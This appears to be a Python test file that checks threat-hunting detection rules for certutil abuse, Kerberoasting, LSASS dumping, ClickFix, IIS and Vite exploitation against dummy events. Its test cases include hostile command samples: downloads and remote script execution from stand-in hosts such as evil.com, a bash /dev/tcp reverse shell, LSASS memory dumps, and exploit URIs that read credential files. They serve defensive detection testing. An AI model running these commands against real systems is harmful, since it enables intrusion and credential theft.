"""Replays dummy events through the regexes/logic of the real hunt files (Python regex, not Splunk/LogScale).
Run: python tests/test_dummy_data.py"""
import re
from collections import defaultdict
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
CERT = (ROOT / "spl/execution/lotl-certutil-web-download.spl").read_text()
KERB = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
LSASS = (ROOT / "cql/credential-access/lsass-memory-access-dumping.cql").read_text()


def py(p):  # SPL/CQL named group -> Python
    return p.replace("(?<url_host>", "(?P<url_host>").replace('\\"', '"')


def spl_matches(src):  # every match(x, "regex") pattern in order
    return [py(m) for m in re.findall(r'match\(\w+, "((?:[^"\\]|\\.)*)"\)', src)]


# ---------- certutil ----------
HOST_RE = py(re.search(r'rex field=cmd max_match=0 "(.*)"\s*$', CERT, re.M).group(1))
_m = spl_matches(CERT)
ALLOW_RE, FILTER_RE, DL_RE, DEC_RE, ENC_RE = _m[0], _m[1], _m[2], _m[3], _m[4]


def certutil(cmd):
    hosts = re.findall(HOST_RE, cmd)
    if hosts and all(re.search(ALLOW_RE, h) for h in hosts):
        return None
    if not re.search(FILTER_RE, cmd):
        return None
    for rx, name in ((DL_RE, "Remote Download"), (DEC_RE, "Payload Decode"), (ENC_RE, "Data Staging / Encode")):
        if re.search(rx, cmd):
            return name
    return "Other"


def test_certutil():
    cases = {
        "certutil -urlcache -f http://evil.com/a.exe a.exe": "Remote Download",
        "certutil /urlcache /f http://evil.com/a a": "Remote Download",
        'certutil.exe "-urlcache" -f ftp://1.2.3.4/a a': "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/crl.crl x": None,
        "certutil -urlcache -f http://internal-ca.corp.local@evil.com/a a": "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/x http://evil.com/y": "Remote Download",
        "certutil -decode a.b64 a.exe": "Payload Decode",
        "certutil /decodehex a b": "Payload Decode",
        "certutil -encode a.exe a.b64": "Data Staging / Encode",
        "certutil -hashfile a.exe SHA256": None,
        r"certutil -dump C:\path-with\decode\file": None,
    }
    for cmd, want in cases.items():
        assert certutil(cmd) == want, (cmd, certutil(cmd), want)


# ---------- kerberoasting ----------
def kerberoast(events, min_unique=3):
    sub = re.search(r'replace\(coalesce\(Account_Name, TargetUserName\), "([^"]*)", ""\)', KERB).group(1)
    allow = re.search(r'NOT in\(acct, ([^)]*)\)', KERB).group(1)
    allow = {a.strip().strip('"') for a in allow.split(",")}
    groups = defaultdict(set)
    for e in events:  # mirrors the coalesce() of classic and XML field names
        enc = e.get("Ticket_Encryption_Type") or e.get("TicketEncryptionType")
        svc = e.get("Service_Name") or e.get("ServiceName")
        if enc != "0x17" or svc.endswith("$") or svc == "krbtgt":
            continue
        acct = re.sub(sub, "", e.get("Account_Name") or e.get("TargetUserName")).lower()
        ip = (e.get("Client_Address") or e.get("IpAddress")).replace("::ffff:", "")
        if acct.endswith("$") or ip == "::1" or acct in allow:
            continue
        groups[(e["t"] // 600, acct, ip)].add(svc)
    return {k[1] for k, v in groups.items() if len(v) >= min_unique}


def ev(acct, svc, ip="::ffff:10.0.0.5", enc="0x17", t=0, xml=False):
    if xml:
        return dict(TargetUserName=acct, ServiceName=svc, IpAddress=ip, TicketEncryptionType=enc, t=t)
    return dict(Account_Name=acct, Service_Name=svc, Client_Address=ip, Ticket_Encryption_Type=enc, t=t)


def test_kerberoast():
    events = (
        [ev("alice@CORP.LOCAL", s) for s in ("sql", "backup", "web")]          # roaster
        + [ev("bob@CORP.LOCAL", "sql", t=i) for i in range(10)]                 # 1 SPN x10: not flagged
        + [ev("WS01$@CORP.LOCAL", s) for s in ("a", "b", "c")]                  # machine acct
        + [ev("SVC_LEGACY_EXAMPLE@CORP.LOCAL", s) for s in ("a", "b", "c")]     # allowlisted, mixed case
        + [ev("carol@CORP.LOCAL", s, enc="0x12") for s in ("a", "b", "c")]      # AES, not RC4
        + [ev("dave@CORP.LOCAL", s, ip="::1") for s in ("a", "b", "c")]         # loopback
        + [ev("erin@CORP.LOCAL", "a", t=0), ev("erin@CORP.LOCAL", "b", t=599), ev("erin@CORP.LOCAL", "c", t=601)]  # split by bucket
        + [ev("frank", s, xml=True) for s in ("sql", "backup", "web")]          # XML-rendered roaster, no @DOMAIN
        + [ev("WS02$", s, xml=True) for s in ("a", "b", "c")]                   # XML-rendered machine acct
    )
    assert kerberoast(events) == {"alice", "frank"}, kerberoast(events)


# ---------- LSASS ----------
def cql_regexes(src):
    return [py(m) for m in re.findall(r"=/((?:[^/\\]|\\.)*)/i", src)]


_r = cql_regexes(LSASS)
IMG_RE, COMSVCS_RE, LSASS_RE, FLAG_RE = _r[0], _r[1], _r[2], _r[3]
TOOL_IMG_RE, SQLD_IMG_RE, SQLD_CMD_RE = _r[4], _r[5], _r[6]


def lsass(image, cmd):
    if not re.search(IMG_RE, image, re.I):
        return None
    if re.search(COMSVCS_RE, cmd, re.I):
        return "comsvcs"
    if re.search(LSASS_RE, cmd, re.I) and re.search(FLAG_RE, cmd, re.I):
        return "flag"
    if re.search(TOOL_IMG_RE, image, re.I):
        return "tool"
    if re.search(SQLD_IMG_RE, image, re.I) and re.search(SQLD_CMD_RE, cmd, re.I):
        return "sqldumper"
    return None


def test_lsass():
    sys32 = r"\Device\HarddiskVolume3\Windows\System32"
    cases = [
        (sys32 + r"\rundll32.exe", r"rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #24 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll,#024 624 x full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #240", None),
        (sys32 + r"\rundll32.exe", r"rundll32 shell32.dll,Control_RunDLL", None),
        (r"\Device\X\procdump64.exe", r"procdump64.exe -accepteula -ma lsass.exe l.dmp", "flag"),
        (r"\Device\X\procdump.exe", r"procdump.exe -ma 672 l.dmp", None),  # known gap: PID, no 'lsass' text
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process lsass | Out-Minidump", "flag"),
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process", None),
        (r"C:\tools\mimikatz.exe", r"mimikatz.exe privilege::debug", "tool"),
        (r"C:\tools\nanodump_x64.exe", r"nanodump_x64.exe --write x", "tool"),
        (r"C:\tools\notrundll32.exe", r"notrundll32.exe comsvcs.dll, MiniDump 1 x full", None),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 624 0 0x01100", "sqldumper"),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 5000 0 0x0120", None),
    ]
    for image, cmd, want in cases:
        assert lsass(image, cmd) == want, (cmd, lsass(image, cmd), want)


# ---------- ClickFix ----------
def test_clickfix_labels():
    text = (ROOT / "cql/command-and-control/clickfix-runmru-powershell-c2.cql").read_text()
    line = next(l for l in text.splitlines() if "Remote Script Fetch" in l)
    rx = re.search(r"CommandLine=/(.*)/i \|", line).group(1)
    for cmd in (
        r'"C:\Windows\System32\mshta.exe" https://evil.top/x.hta',
        r"powershell -c irm 'https://evil.top/a' | iex",
        r'powershell -w h -c "irm https://evil.top/a|iex"',
    ):
        assert re.search(rx, cmd, re.I), cmd
    assert not re.search(rx, "powershell -c Get-Date", re.I)


# ---------- NemesIIS / IIS2Bleed (IIS W3C logs, SPL) ----------
def _read(rel):
    p = ROOT / rel
    return p.read_text(encoding="utf-8") if p.exists() else ""


def iis_signals(uri, query=""):
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    assert spl, "NemesIIS SPL hunt missing"
    full = f"{uri}?{query}"
    score = int(len(uri) > int(re.search(r"sig_long=if\(len\(uri\)>(\d+)", spl).group(1)))
    for name, field, rx in re.findall(r'eval (sig_\w+)=if\(match\((uri|full), "((?:[^"\\]|\\.)*)"\)', spl):
        if name == "sig_shortname_404":
            continue
        rx = re.sub(r"\\x\{([0-9A-Fa-f]{4})\}", r"\\u\1", py(rx))  # PCRE \x{HHHH} -> Python \uHHHH
        score += int(bool(re.search(rx, uri if field == "uri" else full)))
    return score, int(re.search(r"eval min_score=(\d+)", spl).group(1))


def test_nemesiis_request_shape():
    exploit = "/:%E2%80%9D,1)" + "/..." * 8 + "/Windows/WinSxS/amd64_aspnet_webadmin/default.aspx"
    score, min_score = iis_signals(exploit)
    assert score >= min_score, score
    cookieless = "/(X(1)S(abc))" + "/..." * 4 + "/default.aspx"
    assert iis_signals(cookieless)[0] >= min_score
    for benign in ("/api/products/search", "/assets/" + "a" * 300 + ".js", "/shop/item/42"):
        assert iis_signals(benign, "q=" + "x" * 400 + "&page=2")[0] < min_score, benign


def test_iis2bleed_short_name_probe():
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    rx = py(re.search(r'eval sig_shortname_404=if\(status=404 AND match\(uri, "((?:[^"\\]|\\.)*)"\)', spl).group(1))
    assert re.search(rx, "/WEB~1.CON") and re.search(rx, "/APP_DA~1/x")
    assert not re.search(rx, "/web.config") and not re.search(rx, "/about")


# ---------- NemesIIS post-exploitation (CQL, Falcon) ----------
def nemesiis_cql(parent, image, cmd):
    cql = _read("cql/execution/nemesiis-w3wp-msbuild-postexploit.cql")
    assert cql, "NemesIIS CQL hunt missing"
    parent_rx = re.search(r"ParentBaseFileName=/(.*)/i", cql).group(1)
    image_rx = re.search(r"^\| ImageFileName=/(.*)/i", cql, re.M).group(1)
    if not (re.search(parent_rx, parent, re.I) and re.search(image_rx, image, re.I)):
        return None
    for line in cql[cql.index("| case {"):].splitlines()[1:]:
        m = re.search(r'(ImageFileName|CommandLine)=/(.*)/i \| Signal := "([^"]+)"', line)
        if m and re.search(m.group(2), image if m.group(1) == "ImageFileName" else cmd, re.I):
            return m.group(3)
        if line.strip().startswith("*"):
            return re.search(r'"([^"]+)"', line).group(1)
    return None


def test_nemesiis_cql_post_exploitation():
    sys32 = r"\Device\HarddiskVolume3\Windows\System32"
    net = r"\Device\HarddiskVolume3\Windows\Microsoft.NET\Framework64\v4.0.30319"
    assert "MSBuild" in nemesiis_cql("w3wp.exe", net + r"\MSBuild.exe", r"MSBuild.exe C:\ProgramData\DeviceHealth_ab12cd34ef\project.xml")
    assert "Machine Key" in nemesiis_cql("w3wp.exe", sys32 + r"\reg.exe", r"reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0 /s /f AutoGenKeys")
    assert "Scheduled Task" in nemesiis_cql("w3wp.exe", sys32 + r"\schtasks.exe", r"schtasks /create /tn \Microsoft\Windows\DeviceHealth\D1a2b3c4d5e /tr x")
    assert "Temp" in nemesiis_cql("w3wp.exe", sys32 + r"\cmd.exe", r"cmd.exe /c whoami > C:\Windows\TEMP\o_a1b2c3.txt")
    assert "Shell or Recon" in nemesiis_cql("w3wp.exe", sys32 + r"\whoami.exe", "whoami /all")
    assert nemesiis_cql("w3wp.exe", net + r"\vbc.exe", "vbc.exe /noconfig @x.cmdline") is None  # normal ASP.NET compile
    assert nemesiis_cql("w3wp.exe", net + r"\csc.exe", "csc.exe /noconfig @x.cmdline") is None
    assert nemesiis_cql("explorer.exe", sys32 + r"\cmd.exe", "cmd.exe") is None


# ---------- NemesIIS IIS worker children + webshell writes (KQL, Defender) ----------
def test_nemesiis_kql_lists():
    kql = _read("kql/initial-access/nemesiis-iis-w3wp-webshell.kql")
    assert kql, "NemesIIS KQL hunt missing"
    children = re.search(r"let SuspiciousChildren = dynamic\(\[(.*?)\]\)", kql, re.S).group(1).lower()
    assert '"msbuild.exe"' in children and '"cmd.exe"' in children and '"whoami.exe"' in children
    assert '"vbc.exe"' not in children and '"csc.exe"' not in children  # compilation alone is normal
    page_rx = re.search(r'FileName matches regex @"([^"]+)"\s*\n', kql).group(1)
    assert re.search(page_rx, "shell.aspx") and re.search(page_rx, "x.ASHX") and not re.search(page_rx, "App_Web_1.dll")
    keyed_rx = re.search(r'iff\(FileName matches regex @"([^"]+)"', kql).group(1)
    assert re.search(keyed_rx, "_vti_a1b2c3.aspx") and not re.search(keyed_rx, "default.aspx")


# ---------- Vite CVE-2026-140097: shared Node follow-up samples ----------
# (proc, cmd, parent, grandparent, expected label substring or None)
NODE_CASES = [
    ("cmd.exe", 'cmd.exe /d /s /c "whoami"', "node.exe", "", "Recon"),
    ("whoami.exe", "whoami", "node.exe", "", "Recon"),
    ("cmd.exe", 'cmd.exe /d /s /c "curl.exe -s http://203.0.113.9/t"', "node.exe", "", "Download"),
    ("cmd.exe", 'cmd.exe /d /s /c "start /b cmd /c certutil -hashfile cellbudget.exe SHA256"', "node.exe", "", "Download"),
    ("powershell.exe", "powershell.exe -c \"(New-Object Net.WebClient).DownloadString('http://x/a')\"", "node.exe", "", "Download"),
    ("cmd.exe", 'cmd.exe /d /s /c "echo ALIVE"', "node.exe", "", "Watchdog"),
    ("sh", '/bin/sh -c "curl -s http://203.0.113.9/a.sh | sh"', "node", "", "Download"),
    ("sh", '/bin/sh -c "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"', "node", "", "Reverse Shell"),
    ("sh", 'sh -c "/usr/bin/id"', "node", "", "Recon"),
    ("sh", 'sh -c "/usr/bin/id"', "nodejs", "", "Recon"),
    # benign developer activity under node: must NOT match
    ("cmd.exe", 'cmd.exe /d /s /c "git rev-parse --short HEAD"', "node.exe", "", None),
    ("sh", 'sh -c "vite --host 0.0.0.0 --port 5173"', "node", "", None),
    ("sh", 'sh -c "next dev --hostname 0.0.0.0"', "node", "", None),
    ("cmd.exe", "cmd /c npm run build", "node.exe", "", None),
    ("esbuild.exe", "esbuild.exe --service=0.25.0 --ping", "node.exe", "", None),
    ("cmd.exe", 'cmd.exe /c "whoami"', "explorer.exe", "", None),
]


def _kql_list(src, name):
    return [x.lower() for x in re.findall(r'"([^"]+)"', re.search(rf"let {name} = dynamic\(\[(.*?)\]\)", src, re.S).group(1))]


def vite_kql(proc, cmd, parent, grandparent=""):
    """Emulate the Vite KQL hunt: parent/grandparent lists, CmdSignal case labels, and the keep rule."""
    kql = _read("kql/initial-access/vite-dev-server-node-exec.kql")
    assert kql, "Vite KQL hunt missing"
    node, shells, tools = (_kql_list(kql, n) for n in ("NodeProcs", "ShellProcs", "DirectTools"))
    p, pp, gp = proc.lower(), parent.lower(), grandparent.lower()
    if not ((pp in node and (p in tools or p in shells)) or (gp in node and pp in shells and p in tools)):
        return None
    labels = re.findall(r'ProcessCommandLine matches regex @"([^"]+)", "([^"]+)"', kql)
    cmd_label = next((label for rx_, label in labels if re.search(rx_, cmd)), "")
    if p not in tools and not cmd_label:
        return None
    return cmd_label or re.search(r'iff\(isempty\(CmdSignal\), "([^"]+)"', kql).group(1)


def test_vite_kql_node_followup():
    for proc, cmd, parent, gp, want in NODE_CASES:
        got = vite_kql(proc, cmd, parent, gp)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)
    # grandchild: node -> cmd -> whoami.exe is caught even when cmd's own line is unremarkable
    assert vite_kql("whoami.exe", "whoami /all", "cmd.exe", "node.exe")
    assert vite_kql("whoami.exe", "whoami /all", "cmd.exe", "explorer.exe") is None


def cql_label(rel, parent, image, cmd):
    """Apply a CQL hunt's parent/image/CommandLine filters and first-match case labels."""
    cql = _read(rel)
    assert cql, f"{rel} missing"
    if not re.search(re.search(r"ParentBaseFileName=/(.*)/i", cql).group(1), parent, re.I):
        return None
    if not re.search(re.search(r"^\| ImageFileName=/(.*)/i", cql, re.M).group(1), image, re.I):
        return None
    cmd_filter = re.search(r"^\| CommandLine=/(.*)/i", cql, re.M)
    if cmd_filter and not re.search(cmd_filter.group(1), cmd, re.I):
        return None
    for line in cql[cql.index("| case {"):].splitlines()[1:]:
        m = re.search(r'(ImageFileName|CommandLine)=/(.*)/i \| Signal := "([^"]+)"', line)
        if m and re.search(m.group(2), image if m.group(1) == "ImageFileName" else cmd, re.I):
            return m.group(3)
        if line.strip().startswith("*"):
            return re.search(r'"([^"]+)"', line).group(1)
    return None


def test_vite_cql_node_followup():
    for proc, cmd, parent, _gp, want in NODE_CASES:
        image = ("/usr/bin/" if parent == "node" else r"\Device\HarddiskVolume3\Windows\System32" + "\\") + proc
        got = cql_label("cql/execution/vite-node-recon-download.cql", parent, image, cmd)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)


# ---------- Vite CVE-2026-140097: exploit requests in web/proxy logs (SPL) ----------
def vite_spl(uri, query=""):
    from urllib.parse import unquote
    spl = _read("spl/initial-access/vite-dev-server-exploit-requests.spl")
    assert spl, "Vite SPL hunt missing"
    full = unquote(f"{uri}?{query}")
    return {n for n, rx in re.findall(r'eval (sig_\w+)=if\(match\(full, "((?:[^"\\]|\\.)*)"\)', spl) if re.search(py(rx), full)}


def test_vite_spl_requests():
    exploit = "/@id/__vite-browser-external:x%22;import('child_process').then(m=>m.execSync('whoami'))//"
    assert "sig_exploit" in vite_spl(exploit)
    assert "sig_exploit" in vite_spl("/%40id/__vite-optional-peer-dep:a%22%29%3Bimport.meta.glob%28%27/etc/*%27%29")
    for path in ("/@fs/etc/passwd", "/@fs/C:/Users/dev/.ssh/id_rsa", "/@fs/home/dev/app/.env", "/@fs/root/.aws/credentials"):
        assert "sig_fsread" in vite_spl(path), path
    for benign in ("/@vite/client", "/@id/react", "/@id/__vite-browser-external:node:fs",
                   "/@id/__vite-optional-peer-dep:sass:vite", "/@id/__vite-optional-peer-dep:postcss-import:tailwindcss", "/@fs/home/dev/app/src/main.ts",
                   "/node_modules/.vite/deps/react.js", "/@fs/home/dev/app/src/env.ts"):
        assert not vite_spl(benign, "v=1a2b3c"), benign


def test_no_lookbehind_in_kql_or_cql():
    # Defender KQL uses RE2 (no lookbehind); keep CQL portable too.
    for f in list((ROOT / "kql").rglob("*.kql")) + list((ROOT / "cql").rglob("*.cql")):
        assert "(?<=" not in f.read_text(encoding="utf-8") and "(?<!" not in f.read_text(encoding="utf-8"), f.name


def test_cql_regex_literals_escape_slashes():
    # An unescaped / ends a CQL /regex/ early; the delimiter validator cannot see that.
    for f in (ROOT / "cql").rglob("*.cql"):
        for body in re.findall(r"=/(.*)/i\b", f.read_text(encoding="utf-8")):
            assert not re.search(r"(?<!\\)/", body.split("/i ")[0]), (f.name, body)


if __name__ == "__main__":
    failed = 0
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print("PASS", name)
            except AssertionError as e:
                failed += 1
                print("FAIL", name, e)
    raise SystemExit(failed)
